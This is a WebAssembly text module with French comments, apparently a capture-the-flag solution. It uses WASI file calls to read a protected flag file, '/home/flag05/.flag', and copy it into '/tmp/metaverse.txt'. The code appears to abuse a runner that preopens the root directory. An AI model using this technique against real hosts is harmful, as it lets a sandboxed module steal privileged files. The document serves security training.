(module
  ;; ---- imports WASI (wasi_snapshot_preview1) ----
  (import "wasi_snapshot_preview1" "path_open"
    (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"
    (func $fd_read  (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_close"
    (func $fd_close (param i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))

  (memory (export "memory") 1)

  ;; chemins RELATIFS au preopen fd 3 (= "/" si le runner fait --dir /)
  (data (i32.const 0x100) "home/flag05/.flag")   ;; len 17
  (data (i32.const 0x200) "tmp/metaverse.txt")    ;; len 17

  (func $_start (export "_start")
    (local $ret i32) (local $infd i32) (local $outfd i32) (local $n i32)

    ;; open("/home/flag05/.flag", O_RDONLY)
    (local.set $ret
      (call $path_open
        (i32.const 3)      ;; dirfd = preopen "/"
        (i32.const 1)      ;; dirflags = SYMLINK_FOLLOW
        (i32.const 0x100)  ;; path
        (i32.const 17)     ;; path len
        (i32.const 0)      ;; oflags = aucun
        (i64.const 0x6)    ;; rights_base = FD_READ|FD_SEEK
        (i64.const 0x6)    ;; rights_inheriting
        (i32.const 0)      ;; fdflags
        (i32.const 0x300)));; -> fd écrit ici
    (if (i32.ne (local.get $ret) (i32.const 0)) (then (call $proc_exit (i32.const 1))))
    (local.set $infd (i32.load (i32.const 0x300)))

    ;; read(infd, buf=0x400, 4096)   ; iovec {buf,len} à 0x310
    (i32.store (i32.const 0x310) (i32.const 0x400))
    (i32.store (i32.const 0x314) (i32.const 4096))
    (local.set $ret
      (call $fd_read (local.get $infd) (i32.const 0x310) (i32.const 1) (i32.const 0x308)))
    (if (i32.ne (local.get $ret) (i32.const 0)) (then (call $proc_exit (i32.const 1))))
    (local.set $n (i32.load (i32.const 0x308)))
    (drop (call $fd_close (local.get $infd)))
    (if (i32.le_s (local.get $n) (i32.const 0)) (then (call $proc_exit (i32.const 0))))

    ;; open("/tmp/metaverse.txt", O_CREAT|O_APPEND|O_WRONLY)
    (local.set $ret
      (call $path_open
        (i32.const 3)
        (i32.const 1)
        (i32.const 0x200)
        (i32.const 17)
        (i32.const 1)      ;; oflags = O_CREAT
        (i64.const 0x44)   ;; rights_base = FD_WRITE|FD_SEEK
        (i64.const 0x44)
        (i32.const 1)      ;; fdflags = APPEND
        (i32.const 0x304)))
    (if (i32.ne (local.get $ret) (i32.const 0)) (then (call $proc_exit (i32.const 1))))
    (local.set $outfd (i32.load (i32.const 0x304)))

    ;; write(outfd, buf=0x400, n)    ; iovec {buf,len} à 0x318
    (i32.store (i32.const 0x318) (i32.const 0x400))
    (i32.store (i32.const 0x31c) (local.get $n))
    (local.set $ret
      (call $fd_write (local.get $outfd) (i32.const 0x318) (i32.const 1) (i32.const 0x30c)))
    (drop (call $fd_close (local.get $outfd)))
    (call $proc_exit (i32.const 0))
  )
)